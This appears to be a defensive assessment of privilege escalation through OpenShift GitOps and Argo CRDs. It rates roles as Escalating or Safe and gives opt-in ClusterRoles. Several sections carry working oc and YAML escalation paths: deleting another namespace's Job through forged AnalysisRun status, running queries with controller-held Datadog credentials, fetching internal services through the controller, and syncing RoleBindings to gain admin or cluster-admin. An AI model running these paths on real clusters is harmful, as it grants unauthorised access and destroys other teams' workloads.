# openshift-gitops-operator namespace escalation assessment

## Repositories

- Operator:
  - gitops-operator: https://github.com/redhat-developer/gitops-operator
  - argocd-operator: https://github.com/argoproj-labs/argocd-operator
  - argo-rollouts-manager: https://github.com/argoproj-labs/argo-rollouts-manager
- Operand:
  - argo-cd: https://github.com/argoproj/argo-cd
  - argo-rollouts: https://github.com/argoproj/argo-rollouts
  - argocd-image-updater: https://github.com/argoproj-labs/argocd-image-updater
  - gitops-promoter: https://github.com/argoproj-labs/gitops-promoter
  - argo-helm: https://github.com/argoproj/argo-helm

## Summary

| CRD | admin | edit | view |
|-----|-------|------|------|
| `analysisruns.argoproj.io` | Escalating | [Escalating](#analysisrunsargoprojio-edit) | [Escalating](#analysisrunsargoprojio-view) |
| `analysistemplates.argoproj.io` | Escalating | [Escalating](#analysistemplatesargoprojio-edit) | [Safe](#analysistemplatesargoprojio-view) |
| `applications.argoproj.io` | Escalating | [Escalating](#applicationsargoprojio-edit) | [Escalating](#applicationsargoprojio-view) |
| `applicationsets.argoproj.io` | Escalating | [Escalating](#applicationsetsargoprojio-edit) | [Safe](#applicationsetsargoprojio-view) |
| `appprojects.argoproj.io` | Escalating | [Escalating](#appprojectsargoprojio-edit) | [Safe](#appprojectsargoprojio-view) |
| `argocdcommitstatuses.promoter.argoproj.io` | Escalating | [Escalating](#argocdcommitstatusespromoterargoprojio-edit) | [Escalating](#argocdcommitstatusespromoterargoprojio-view) |
| `argocds.argoproj.io` | Escalating | [Escalating](#argocdsargoprojio-edit) | [Escalating](#argocdsargoprojio-view) |
| `changetransferpolicies.promoter.argoproj.io` | Escalating | [Escalating](#changetransferpoliciespromoterargoprojio-edit) | [Escalating](#changetransferpoliciespromoterargoprojio-view) |
| `commitstatuses.promoter.argoproj.io` | Escalating | [Escalating](#commitstatusespromoterargoprojio-edit) | [Escalating](#commitstatusespromoterargoprojio-view) |
| `controllerconfigurations.promoter.argoproj.io` | Escalating | [Escalating](#controllerconfigurationspromoterargoprojio-edit) | [Escalating](#controllerconfigurationspromoterargoprojio-view) |
| `experiments.argoproj.io` | Escalating | [Escalating](#experimentsargoprojio-edit) | [Safe](#experimentsargoprojio-view) |
| `gitcommitstatuses.promoter.argoproj.io` | Escalating | [Escalating](#gitcommitstatusespromoterargoprojio-edit) | [Escalating](#gitcommitstatusespromoterargoprojio-view) |
| `gitrepositories.promoter.argoproj.io` | Escalating | [Escalating](#gitrepositoriespromoterargoprojio-edit) | [Escalating](#gitrepositoriespromoterargoprojio-view) |
| `imageupdaters.argocd-image-updater.argoproj.io` | Escalating | [Escalating](#imageupdatersargocd-image-updaterargoprojio-edit) | [Safe](#imageupdatersargocd-image-updaterargoprojio-view) |
| `namespacemanagements.argoproj.io` | Escalating | [Escalating](#namespacemanagementsargoprojio-edit) | [Escalating](#namespacemanagementsargoprojio-view) |
| `notificationsconfigurations.argoproj.io` | Escalating | [Escalating](#notificationsconfigurationsargoprojio-edit) | [Escalating](#notificationsconfigurationsargoprojio-view) |
| `promotionstrategies.promoter.argoproj.io` | Escalating | [Escalating](#promotionstrategiespromoterargoprojio-edit) | [Escalating](#promotionstrategiespromoterargoprojio-view) |
| `pullrequests.promoter.argoproj.io` | Escalating | [Escalating](#pullrequestspromoterargoprojio-edit) | [Escalating](#pullrequestspromoterargoprojio-view) |
| `revertcommits.promoter.argoproj.io` | Escalating | [Escalating](#revertcommitspromoterargoprojio-edit) | [Escalating](#revertcommitspromoterargoprojio-view) |
| `rolloutmanagers.argoproj.io` | Escalating | [Escalating](#rolloutmanagersargoprojio-edit) | [Escalating](#rolloutmanagersargoprojio-view) |
| `rollouts.argoproj.io` | Escalating | [Escalating](#rolloutsargoprojio-edit) | [Safe](#rolloutsargoprojio-view) |
| `scheduledcommitstatuses.promoter.argoproj.io` | Escalating | [Escalating](#scheduledcommitstatusespromoterargoprojio-edit) | [Escalating](#scheduledcommitstatusespromoterargoprojio-view) |
| `scmproviders.promoter.argoproj.io` | Escalating | [Escalating](#scmproviderspromoterargoprojio-edit) | [Escalating](#scmproviderspromoterargoprojio-view) |
| `timedcommitstatuses.promoter.argoproj.io` | Escalating | [Escalating](#timedcommitstatusespromoterargoprojio-edit) | [Escalating](#timedcommitstatusespromoterargoprojio-view) |
| `webrequestcommitstatuses.promoter.argoproj.io` | Escalating | [Escalating](#webrequestcommitstatusespromoterargoprojio-edit) | [Escalating](#webrequestcommitstatusespromoterargoprojio-view) |

Out of scope (cluster scoped): `clusteranalysistemplates.argoproj.io`, `clusterscmproviders.promoter.argoproj.io`, `gitopsservices.pipelines.openshift.io`

## Conflicts

**Argo Rollouts aggregation.** Upstream argo-rollouts ships ClusterRoles that aggregate `rollouts`, `experiments`, `analysistemplates`, `clusteranalysistemplates` and `analysisruns` to `view` and `edit` ([view](https://github.com/argoproj/argo-rollouts/blob/b6bd3bcf8f60d717a98763d26acc983db7f97cb0/manifests/base/argo-rollouts-aggregate-roles.yaml#L1-L23), [edit](https://github.com/argoproj/argo-rollouts/blob/b6bd3bcf8f60d717a98763d26acc983db7f97cb0/manifests/base/argo-rollouts-aggregate-roles.yaml#L26-L55)); the argo-helm chart does the same by default ([chart](https://github.com/argoproj/argo-helm/blob/75a25748717eb8198c974d019361d9360277021a/charts/argo-rollouts/templates/aggregate-roles.yaml#L1-L55), [default](https://github.com/argoproj/argo-helm/blob/75a25748717eb8198c974d019361d9360277021a/charts/argo-rollouts/values.yaml#L9-L10)). argo-rollouts-manager, which OpenShift GitOps embeds, creates the same `argo-rollouts-aggregate-to-*` ClusterRoles itself whenever a RolloutManager reconciles ([reconcile](https://github.com/argoproj-labs/argo-rollouts-manager/blob/67002e569d7f7de26a60a1f5a8d0b4924931b4da/controllers/reconcile.go#L80-L96), [edit rules](https://github.com/argoproj-labs/argo-rollouts-manager/blob/67002e569d7f7de26a60a1f5a8d0b4924931b4da/controllers/resources.go#L1327-L1354), [view rules](https://github.com/argoproj-labs/argo-rollouts-manager/blob/67002e569d7f7de26a60a1f5a8d0b4924931b4da/controllers/resources.go#L1357-L1378)). Source analysis shows cross-namespace effects through the cluster-scoped controller, so `rollouts`, `experiments`, `analysistemplates` and `analysisruns` edit and `analysisruns` view are classified Escalating (rules 5.1 and 5.5). `clusteranalysistemplates` is cluster scoped and Escalating by rule 1. The static ClusterRoles in this directory do not stop the operator from aggregating these permissions on its own; that needs an operator change.

**Argo CD aggregation in argo-helm.** argo-cd itself ships only component service-account ClusterRoles ([manifests/cluster-rbac](https://github.com/argoproj/argo-cd/blob/71576a24e898f50c9bf5e31b6930d81d4ac7717d/manifests/cluster-rbac/server/argocd-server-clusterrole.yaml#L1-L39)). The argo-helm `argo-cd` chart can optionally aggregate `applications`, `applicationsets` and `appprojects` to `view` and `edit` (`createAggregateRoles`, default `false`; [chart](https://github.com/argoproj/argo-helm/blob/75a25748717eb8198c974d019361d9360277021a/charts/argo-cd/templates/aggregate-roles.yaml#L1-L70), [default](https://github.com/argoproj/argo-helm/blob/75a25748717eb8198c974d019361d9360277021a/charts/argo-cd/values.yaml#L19-L21)). That opt-in upstream opinion disagrees with the Escalating edit decisions for all three CRDs and the Escalating view decision for `applications`, which rest on the source behaviour described in their sections (rules 5.1, 5.2 and 5.5).

**Unaggregated upstream user roles versus source.** Rules 3 and 4 were applied to user-facing ClusterRoles found in the operator and operand repositories (kubebuilder `<kind>_editor_role.yaml`/`<kind>_viewer_role.yaml`), whether or not they are installed by the repository's kustomization. Controller service-account roles were not treated as user-facing roles. Under that reading, view roles for `argocds`, `namespacemanagements`, `notificationsconfigurations`, `rolloutmanagers` and every namespaced `promoter.argoproj.io` kind, plus edit roles for `gitcommitstatuses`, `revertcommits`, `scheduledcommitstatuses`, `scmproviders` and `timedcommitstatuses`, are Escalating even though the source review found no escalation path for them. Each such section says "No exploit demonstrated".

## analysisruns.argoproj.io edit

**Decision:** Escalating

OpenShift GitOps runs the Argo Rollouts controller cluster-scoped from `openshift-gitops` by default (`CLUSTER_SCOPED_ARGO_ROLLOUTS_NAMESPACES`, [CSV](https://github.com/redhat-developer/gitops-operator/blob/4d6687ea0787def33b442ab616cc9561397c6782/bundle/manifests/gitops-operator.clusterserviceversion.yaml#L970-L973)). It binds a ClusterRole that reads Secrets, creates and deletes Jobs and updates Istio VirtualServices in every namespace ([rules](https://github.com/argoproj-labs/argo-rollouts-manager/blob/67002e569d7f7de26a60a1f5a8d0b4924931b4da/controllers/resources.go#L948-L1294), [binding](https://github.com/argoproj-labs/argo-rollouts-manager/blob/67002e569d7f7de26a60a1f5a8d0b4924931b4da/controllers/reconcile.go#L61-L78)). AnalysisRun fields drive that controller in three ways that go beyond the namespace. (1) The CRD has no status subresource ([bundle CRD](https://github.com/redhat-developer/gitops-operator/blob/4d6687ea0787def33b442ab616cc9561397c6782/bundle/manifests/argoproj.io_analysisruns.yaml#L3702)), so an editor can write `status.metricResults[].measurements[].metadata` `job-name`/`job-namespace`. With `spec.terminate: true` the controller terminates that "incomplete" measurement and deletes the named Job in the named namespace ([job keys](https://github.com/argoproj/argo-rollouts/blob/b6bd3bcf8f60d717a98763d26acc983db7f97cb0/metricproviders/job/job.go#L25-L30), [Terminate](https://github.com/argoproj/argo-rollouts/blob/b6bd3bcf8f60d717a98763d26acc983db7f97cb0/metricproviders/job/job.go#L214-L248), [incomplete measurements](https://github.com/argoproj/argo-rollouts/blob/b6bd3bcf8f60d717a98763d26acc983db7f97cb0/analysis/analysis.go#L176-L198)); this is rule 5.1. (2) The Datadog (`secretRef.namespaced` defaults to false), InfluxDB, New Relic (`profile`) and Wavefront providers read their credential Secrets from the controller's namespace ([defaults.Namespace](https://github.com/argoproj/argo-rollouts/blob/b6bd3bcf8f60d717a98763d26acc983db7f97cb0/utils/defaults/defaults.go#L257-L270), [Datadog](https://github.com/argoproj/argo-rollouts/blob/b6bd3bcf8f60d717a98763d26acc983db7f97cb0/metricproviders/datadog/datadog.go#L434-L459), [InfluxDB](https://github.com/argoproj/argo-rollouts/blob/b6bd3bcf8f60d717a98763d26acc983db7f97cb0/metricproviders/influxdb/influxdb.go#L116-L135), [New Relic](https://github.com/argoproj/argo-rollouts/blob/b6bd3bcf8f60d717a98763d26acc983db7f97cb0/metricproviders/newrelic/newrelic.go#L203-L212), [Wavefront](https://github.com/argoproj/argo-rollouts/blob/b6bd3bcf8f60d717a98763d26acc983db7f97cb0/metricproviders/wavefront/wavefront.go#L198-L203)), not the AnalysisRun's. An editor can run queries with platform credentials they cannot read and get the results in status (rule 5.1). (3) The web provider sends arbitrary HTTP requests from the controller pod and stores non-JSON response bodies verbatim in status ([web provider](https://github.com/argoproj/argo-rollouts/blob/b6bd3bcf8f60d717a98763d26acc983db7f97cb0/metricproviders/webmetric/webmetric.go#L64-L136)). Upstream aggregates this resource to `edit`; see Conflicts.

### Escalation path

```shell
# As a user with only namespace edit on "team-a" (cluster-scoped RolloutManager in openshift-gitops).
# 1) The controller deletes a Job in another namespace, named in a pre-populated measurement:
oc apply -n team-a -f - <<EOF
apiVersion: argoproj.io/v1alpha1
kind: AnalysisRun
metadata:
  name: terminate-foreign-job
spec:
  terminate: true
  metrics:
  - name: m
    provider:
      job:
        spec:
          template:
            spec:
              restartPolicy: Never
              containers:
              - name: c
                image: registry.access.redhat.com/ubi9/ubi-minimal
                command: ["true"]
status:
  phase: Running
  metricResults:
  - name: m
    phase: Running
    measurements:
    - phase: Running
      startedAt: "2026-01-01T00:00:00Z"
      metadata:
        job-name: nightly-backup
        job-namespace: team-b
EOF
# Administrator-side check, run with a separate authorized kubeconfig (the namespace user gets Forbidden):
oc --kubeconfig=admin.kubeconfig get job nightly-backup -n team-b      # NotFound once the controller terminates the measurement

# 2) Query Datadog with the credentials stored in the controller namespace (openshift-gitops):
oc apply -n team-a -f - <<EOF
apiVersion: argoproj.io/v1alpha1
kind: AnalysisRun
metadata:
  name: controller-credentials
spec:
  metrics:
  - name: q
    provider:
      datadog:
        apiVersion: v2
        query: "avg:system.cpu.user{team:team-b}"
EOF
oc get analysisrun controller-credentials -n team-a -o jsonpath='{.status.metricResults[0].measurements[0].value}'
```

### Opt-in ClusterRole

A cluster-admin who accepts this path for specific users can create the role below (v1alpha1) and bind it in the namespaces where those users need it.

```yaml
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: analysisruns.argoproj.io-v1alpha1-edit-escalating
rules:
- apiGroups: ["argoproj.io"]
  resources: ["analysisruns"]
  verbs: ["create", "update", "patch", "delete"]
```

```shell
oc apply -f analysisruns.argoproj.io-v1alpha1-edit-escalating.yaml
oc adm policy add-role-to-user analysisruns.argoproj.io-v1alpha1-edit-escalating <trusted-user> -n <namespace>
```

### Sources

- https://github.com/redhat-developer/gitops-operator/blob/4d6687ea0787def33b442ab616cc9561397c6782/bundle/manifests/argoproj.io_analysisruns.yaml#L3702
- https://github.com/argoproj/argo-rollouts/blob/b6bd3bcf8f60d717a98763d26acc983db7f97cb0/metricproviders/job/job.go#L25-L30
- https://github.com/argoproj/argo-rollouts/blob/b6bd3bcf8f60d717a98763d26acc983db7f97cb0/metricproviders/job/job.go#L214-L248
- https://github.com/argoproj/argo-rollouts/blob/b6bd3bcf8f60d717a98763d26acc983db7f97cb0/analysis/analysis.go#L176-L198
- https://github.com/argoproj/argo-rollouts/blob/b6bd3bcf8f60d717a98763d26acc983db7f97cb0/utils/defaults/defaults.go#L257-L270
- https://github.com/argoproj/argo-rollouts/blob/b6bd3bcf8f60d717a98763d26acc983db7f97cb0/metricproviders/datadog/datadog.go#L434-L459
- https://github.com/argoproj/argo-rollouts/blob/b6bd3bcf8f60d717a98763d26acc983db7f97cb0/metricproviders/influxdb/influxdb.go#L116-L135
- https://github.com/argoproj/argo-rollouts/blob/b6bd3bcf8f60d717a98763d26acc983db7f97cb0/metricproviders/newrelic/newrelic.go#L203-L212
- https://github.com/argoproj/argo-rollouts/blob/b6bd3bcf8f60d717a98763d26acc983db7f97cb0/metricproviders/wavefront/wavefront.go#L198-L203
- https://github.com/argoproj/argo-rollouts/blob/b6bd3bcf8f60d717a98763d26acc983db7f97cb0/metricproviders/webmetric/webmetric.go#L64-L136
- https://github.com/argoproj-labs/argo-rollouts-manager/blob/67002e569d7f7de26a60a1f5a8d0b4924931b4da/controllers/resources.go#L948-L1294
- https://github.com/argoproj-labs/argo-rollouts-manager/blob/67002e569d7f7de26a60a1f5a8d0b4924931b4da/controllers/resources.go#L1065-L1077
- https://github.com/argoproj-labs/argo-rollouts-manager/blob/67002e569d7f7de26a60a1f5a8d0b4924931b4da/controllers/resources.go#L1132-L1147
- https://github.com/argoproj-labs/argo-rollouts-manager/blob/67002e569d7f7de26a60a1f5a8d0b4924931b4da/controllers/reconcile.go#L61-L78
- https://github.com/redhat-developer/gitops-operator/blob/4d6687ea0787def33b442ab616cc9561397c6782/bundle/manifests/gitops-operator.clusterserviceversion.yaml#L970-L973
- https://github.com/redhat-developer/gitops-operator/blob/4d6687ea0787def33b442ab616cc9561397c6782/cmd/main.go#L384-L405
- https://github.com/argoproj/argo-rollouts/blob/b6bd3bcf8f60d717a98763d26acc983db7f97cb0/manifests/base/argo-rollouts-aggregate-roles.yaml#L26-L55

## analysisruns.argoproj.io view

**Decision:** Escalating

The controller writes secret-derived and controller-fetched data into AnalysisRun status. Secret arguments (`args[].valueFrom.secretKeyRef`) are resolved from Secrets in the run's namespace and substituted into the metric before it runs ([resolveArgs](https://github.com/argoproj/argo-rollouts/blob/b6bd3bcf8f60d717a98763d26acc983db7f97cb0/analysis/analysis.go#L258-L333)). The provider metadata is then stored from that resolved metric ([GetMetadata](https://github.com/argoproj/argo-rollouts/blob/b6bd3bcf8f60d717a98763d26acc983db7f97cb0/analysis/analysis.go#L365-L376)): `status.metricResults[].metadata.ResolvedPrometheusQuery` for Prometheus ([source](https://github.com/argoproj/argo-rollouts/blob/b6bd3bcf8f60d717a98763d26acc983db7f97cb0/metricproviders/prometheus/prometheus.go#L49-L56)) and the resolved NRQL query for New Relic ([source](https://github.com/argoproj/argo-rollouts/blob/b6bd3bcf8f60d717a98763d26acc983db7f97cb0/metricproviders/newrelic/newrelic.go#L184-L191)). Redaction only applies to logs. `measurements[].value` also holds web response bodies fetched from the controller pod and query results obtained with controller-namespace credentials. The `view` role cannot read Secrets, but get/list/watch on analysisruns would expose secret values and that data (rule 5.1). Upstream aggregates this resource to `view`; see Conflicts.

### Escalation path

```shell
# An AnalysisTemplate in team-a embeds a secret argument in its Prometheus query, e.g.
#   args: [{name: token, valueFrom: {secretKeyRef: {name: metrics-token, key: token}}}]
#   query: sum(rate(http_requests_total{token="{{args.token}}"}[5m]))
# As a user with only namespace view on "team-a":
oc get secret metrics-token -n team-a     # Forbidden for the view role
oc get analysisruns.argoproj.io -n team-a \
  -o jsonpath='{range .items[*].status.metricResults[*]}{.metadata.ResolvedPrometheusQuery}{"\n"}{end}'
```

### Opt-in ClusterRole

A cluster-admin who accepts this path for specific users can create the role below (v1alpha1) and bind it in the namespaces where those users need it.

```yaml
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: analysisruns.argoproj.io-v1alpha1-view-escalating
rules:
- apiGroups: ["argoproj.io"]
  resources: ["analysisruns"]
  verbs: ["get", "list", "watch"]
```

```shell
oc apply -f analysisruns.argoproj.io-v1alpha1-view-escalating.yaml
oc adm policy add-role-to-user analysisruns.argoproj.io-v1alpha1-view-escalating <trusted-user> -n <namespace>
```

### Sources

- https://github.com/argoproj/argo-rollouts/blob/b6bd3bcf8f60d717a98763d26acc983db7f97cb0/analysis/analysis.go#L258-L333
- https://github.com/argoproj/argo-rollouts/blob/b6bd3bcf8f60d717a98763d26acc983db7f97cb0/analysis/analysis.go#L365-L376
- https://github.com/argoproj/argo-rollouts/blob/b6bd3bcf8f60d717a98763d26acc983db7f97cb0/metricproviders/prometheus/prometheus.go#L49-L56
- https://github.com/argoproj/argo-rollouts/blob/b6bd3bcf8f60d717a98763d26acc983db7f97cb0/metricproviders/newrelic/newrelic.go#L184-L191
- https://github.com/argoproj/argo-rollouts/blob/b6bd3bcf8f60d717a98763d26acc983db7f97cb0/metricproviders/webmetric/webmetric.go#L64-L136
- https://github.com/argoproj/argo-rollouts/blob/b6bd3bcf8f60d717a98763d26acc983db7f97cb0/manifests/base/argo-rollouts-aggregate-roles.yaml#L1-L23
- https://github.com/argoproj-labs/argo-rollouts-manager/blob/67002e569d7f7de26a60a1f5a8d0b4924931b4da/controllers/resources.go#L1357-L1378

## analysistemplates.argoproj.io edit

**Decision:** Escalating

The controller only reads AnalysisTemplates, but their `spec.metrics[].provider` content is copied into every AnalysisRun the controller creates for a Rollout or Experiment that references the template ([Rollout](https://github.com/argoproj/argo-rollouts/blob/b6bd3bcf8f60d717a98763d26acc983db7f97cb0/rollout/analysis.go#L506-L518), [Experiment](https://github.com/argoproj/argo-rollouts/blob/b6bd3bcf8f60d717a98763d26acc983db7f97cb0/experiments/experiment.go#L748-L758)). A template author therefore controls the same controller actions as an AnalysisRun author: credential Secrets read from the controller's namespace ([Datadog](https://github.com/argoproj/argo-rollouts/blob/b6bd3bcf8f60d717a98763d26acc983db7f97cb0/metricproviders/datadog/datadog.go#L434-L459), [InfluxDB](https://github.com/argoproj/argo-rollouts/blob/b6bd3bcf8f60d717a98763d26acc983db7f97cb0/metricproviders/influxdb/influxdb.go#L116-L135), [New Relic](https://github.com/argoproj/argo-rollouts/blob/b6bd3bcf8f60d717a98763d26acc983db7f97cb0/metricproviders/newrelic/newrelic.go#L203-L212), [Wavefront](https://github.com/argoproj/argo-rollouts/blob/b6bd3bcf8f60d717a98763d26acc983db7f97cb0/metricproviders/wavefront/wavefront.go#L198-L203)) and HTTP requests from the controller pod with the response stored in status ([web provider](https://github.com/argoproj/argo-rollouts/blob/b6bd3bcf8f60d717a98763d26acc983db7f97cb0/metricproviders/webmetric/webmetric.go#L64-L136)). Editing a template also changes the analysis behind every Rollout in the namespace that references it. This is rule 5.1. Upstream aggregates this resource to `edit`; see Conflicts.

### Escalation path

```shell
# As a user with only namespace edit on "team-a" (cluster-scoped RolloutManager in openshift-gitops):
oc apply -n team-a -f - <<EOF
apiVersion: argoproj.io/v1alpha1
kind: AnalysisTemplate
metadata:
  name: controller-request
spec:
  metrics:
  - name: fetch
    provider:
      web:
        url: http://internal-service.team-b.svc:8080/config
EOF
# Any Rollout or Experiment step that references "controller-request" creates an AnalysisRun;
# the controller pod performs the request and stores the response body in status:
oc get analysisruns -n team-a -o jsonpath='{.items[*].status.metricResults[*].measurements[*].value}'
```

### Opt-in ClusterRole

A cluster-admin who accepts this path for specific users can create the role below (v1alpha1) and bind it in the namespaces where those users need it.

```yaml
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: analysistemplates.argoproj.io-v1alpha1-edit-escalating
rules:
- apiGroups: ["argoproj.io"]
  resources: ["analysistemplates"]
  verbs: ["create", "update", "patch", "delete"]
```

```shell
oc apply -f analysistemplates.argoproj.io-v1alpha1-edit-escalating.yaml
oc adm policy add-role-to-user analysistemplates.argoproj.io-v1alpha1-edit-escalating <trusted-user> -n <namespace>
```

### Sources

- https://github.com/argoproj/argo-rollouts/blob/b6bd3bcf8f60d717a98763d26acc983db7f97cb0/rollout/analysis.go#L506-L518
- https://github.com/argoproj/argo-rollouts/blob/b6bd3bcf8f60d717a98763d26acc983db7f97cb0/experiments/experiment.go#L748-L758
- https://github.com/argoproj/argo-rollouts/blob/b6bd3bcf8f60d717a98763d26acc983db7f97cb0/metricproviders/datadog/datadog.go#L434-L459
- https://github.com/argoproj/argo-rollouts/blob/b6bd3bcf8f60d717a98763d26acc983db7f97cb0/metricproviders/influxdb/influxdb.go#L116-L135
- https://github.com/argoproj/argo-rollouts/blob/b6bd3bcf8f60d717a98763d26acc983db7f97cb0/metricproviders/newrelic/newrelic.go#L203-L212
- https://github.com/argoproj/argo-rollouts/blob/b6bd3bcf8f60d717a98763d26acc983db7f97cb0/metricproviders/wavefront/wavefront.go#L198-L203
- https://github.com/argoproj/argo-rollouts/blob/b6bd3bcf8f60d717a98763d26acc983db7f97cb0/metricproviders/webmetric/webmetric.go#L64-L136
- https://github.com/argoproj-labs/argo-rollouts-manager/blob/67002e569d7f7de26a60a1f5a8d0b4924931b4da/controllers/resources.go#L988-L1000
- https://github.com/argoproj/argo-rollouts/blob/b6bd3bcf8f60d717a98763d26acc983db7f97cb0/manifests/base/argo-rollouts-aggregate-roles.yaml#L26-L55

## analysistemplates.argoproj.io view

**Decision:** Safe

AnalysisTemplate has only a `spec` and no status ([types](https://github.com/argoproj/argo-rollouts/blob/b6bd3bcf8f60d717a98763d26acc983db7f97cb0/pkg/apis/rollouts/v1alpha1/analysis_types.go#L39-L44)). The controller only reads it ([controller rules](https://github.com/argoproj-labs/argo-rollouts-manager/blob/67002e569d7f7de26a60a1f5a8d0b4924931b4da/controllers/resources.go#L988-L1000)), so its content is exactly what an author in the same namespace wrote. Secret arguments are stored only as `secretKeyRef` references (name and key), never as resolved values ([types](https://github.com/argoproj/argo-rollouts/blob/b6bd3bcf8f60d717a98763d26acc983db7f97cb0/pkg/apis/rollouts/v1alpha1/analysis_types.go#L421-L447)). Nothing from other namespaces, cluster scoped resources or Secrets is copied in, so reading it is equivalent to reading a ConfigMap in the namespace. Upstream also aggregates it to `view`.

### Fields

| Field | Purpose | Why safe |
|-------|---------|----------|
| `spec.metrics[]` (`name`, `interval`, `initialDelay`, `count`, `successCondition`, `failureCondition`, `failureLimit`, `inconclusiveLimit`, `consecutiveErrorLimit`, `consecutiveSuccessLimit`) | Measurement schedule and pass/fail expressions | Author-written scalars and expressions; the controller never writes them ([source](https://github.com/argoproj/argo-rollouts/blob/b6bd3bcf8f60d717a98763d26acc983db7f97cb0/pkg/apis/rollouts/v1alpha1/analysis_types.go#L90-L128)) |
| `spec.metrics[].provider` (`prometheus`, `kayenta`, `web`, `datadog`, `wavefront`, `newRelic`, `job`, `cloudWatch`, `graphite`, `influxdb`, `skywalking`, `plugin`) | Provider query, endpoint or Job definition | Author-written configuration; credentials are referenced by Secret name or profile, not stored ([source](https://github.com/argoproj/argo-rollouts/blob/b6bd3bcf8f60d717a98763d26acc983db7f97cb0/pkg/apis/rollouts/v1alpha1/analysis_types.go#L173-L201)) |
| `spec.args[]` (`name`, `value`, `valueFrom.secretKeyRef`, `valueFrom.fieldRef`) | Template arguments | Secret arguments are references only; resolved values are never written back ([source](https://github.com/argoproj/argo-rollouts/blob/b6bd3bcf8f60d717a98763d26acc983db7f97cb0/pkg/apis/rollouts/v1alpha1/analysis_types.go#L421-L447)) |
| `spec.dryRun[]` | Metrics evaluated without affecting the result | Metric names only ([source](https://github.com/argoproj/argo-rollouts/blob/b6bd3bcf8f60d717a98763d26acc983db7f97cb0/pkg/apis/rollouts/v1alpha1/analysis_types.go#L55-L79)) |
| `spec.measurementRetention[]` | Number of measurements kept per metric | Name and integer ([source](https://github.com/argoproj/argo-rollouts/blob/b6bd3bcf8f60d717a98763d26acc983db7f97cb0/pkg/apis/rollouts/v1alpha1/analysis_types.go#L55-L79)) |
| `spec.templates[]` (`templateName`, `clusterScope`) | Nested template references | Names only ([source](https://github.com/argoproj/argo-rollouts/blob/b6bd3bcf8f60d717a98763d26acc983db7f97cb0/pkg/apis/rollouts/v1alpha1/analysis_types.go#L55-L79)) |

### Sources

- https://github.com/argoproj/argo-rollouts/blob/b6bd3bcf8f60d717a98763d26acc983db7f97cb0/pkg/apis/rollouts/v1alpha1/analysis_types.go#L39-L201
- https://github.com/argoproj/argo-rollouts/blob/b6bd3bcf8f60d717a98763d26acc983db7f97cb0/pkg/apis/rollouts/v1alpha1/analysis_types.go#L421-L447
- https://github.com/argoproj-labs/argo-rollouts-manager/blob/67002e569d7f7de26a60a1f5a8d0b4924931b4da/controllers/resources.go#L988-L1000
- https://github.com/argoproj/argo-rollouts/blob/b6bd3bcf8f60d717a98763d26acc983db7f97cb0/manifests/base/argo-rollouts-aggregate-roles.yaml#L1-L23

## applications.argoproj.io edit

**Decision:** Escalating

The Argo CD application controller syncs whatever `spec.source`/`spec.sources` render into `spec.destination` using its own service account. Sync impersonation is off unless enabled in `argocd-cm` ([sync.go](https://github.com/argoproj/argo-cd/blob/71576a24e898f50c9bf5e31b6930d81d4ac7717d/controller/sync.go#L263-L276)). Applications are reconciled in the Argo CD control-plane namespace and, for apps-in-any-namespace, in configured source namespaces ([appcontroller.go](https://github.com/argoproj/argo-cd/blob/71576a24e898f50c9bf5e31b6930d81d4ac7717d/controller/appcontroller.go#L2632-L2648)). Their limits come only from AppProjects in the control-plane namespace, and the `default` project allows any repository, destination and cluster scoped kind ([server.go](https://github.com/argoproj/argo-cd/blob/71576a24e898f50c9bf5e31b6930d81d4ac7717d/server/server.go#L292-L299)). For a namespace-scoped instance, gitops-operator rewrites the controller's Role to the rules of the cluster `admin` ClusterRole plus monitoring.coreos.com `*` ([hook](https://github.com/redhat-developer/gitops-operator/blob/4d6687ea0787def33b442ab616cc9561397c6782/controllers/argocd/openshift/openshift.go#L91-L110), [rules](https://github.com/redhat-developer/gitops-operator/blob/4d6687ea0787def33b442ab616cc9561397c6782/controllers/argocd/openshift/openshift.go#L227-L268)). For the default `openshift-gitops` instance its ClusterRole includes `*` on rbac.authorization.k8s.io, namespaces and cluster configuration APIs ([hook](https://github.com/redhat-developer/gitops-operator/blob/4d6687ea0787def33b442ab616cc9561397c6782/controllers/argocd/openshift/openshift.go#L35-L43), [rules](https://github.com/redhat-developer/gitops-operator/blob/4d6687ea0787def33b442ab616cc9561397c6782/controllers/argocd/openshift/openshift.go#L318-L473)). Repositories are fetched with credentials stored as Secrets in the control-plane namespace ([secrets.go](https://github.com/argoproj/argo-cd/blob/71576a24e898f50c9bf5e31b6930d81d4ac7717d/util/db/secrets.go#L26-L38), [state.go](https://github.com/argoproj/argo-cd/blob/71576a24e898f50c9bf5e31b6930d81d4ac7717d/controller/state.go#L344-L347)). A namespace editor can therefore create RoleBindings and other objects the `edit` role cannot, write into other namespaces and cluster scoped resources, and use another namespace's repository credentials (rules 5.1 and 5.2).

### Escalation path

```shell
# Case A: alice has only "edit" in team-a, which hosts a namespace-scoped ArgoCD instance
# (team-a is that instance's control-plane namespace; AppProject "default" allows "*").
# https://git.example.com/team-a/rbac contains a RoleBinding of ClusterRole "admin" to alice.
oc auth can-i create rolebindings -n team-a        # no
oc apply -n team-a -f - <<EOF
apiVersion: argoproj.io/v1alpha1
kind: Application
metadata:
  name: escalate
spec:
  project: default
  source:
    repoURL: https://git.example.com/team-a/rbac
    path: .
    targetRevision: HEAD
  destination:
    server: https://kubernetes.default.svc
    namespace: team-a
  syncPolicy:
    automated: {}
EOF
oc auth can-i create rolebindings -n team-a        # yes, after the controller syncs the RoleBinding

# Case B: bob has only "edit" in openshift-gitops. The same Application pointing at a path that contains a
# ClusterRoleBinding to cluster-admin is applied by the controller service account, which holds "*" on
# rbac.authorization.k8s.io cluster-wide:
oc auth can-i '*' '*' --all-namespaces             # yes, after the sync
```

### Opt-in ClusterRole

A cluster-admin who accepts this path for specific users can create the role below (v1alpha1) and bind it in the namespaces where those users need it.

```yaml
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: applications.argoproj.io-v1alpha1-edit-escalating
rules:
- apiGroups: ["argoproj.io"]
  resources: ["applications"]
  verbs: ["create", "update", "patch", "delete"]
```

```shell
oc apply -f applications.argoproj.io-v1alpha1-edit-escalating.yaml
oc adm policy add-role-to-user applications.argoproj.io-v1alpha1-edit-escalating <trusted-user> -n <namespace>
```

### Sources

- https://github.com/argoproj/argo-cd/blob/71576a24e898f50c9bf5e31b6930d81d4ac7717d/controller/sync.go#L263-L276
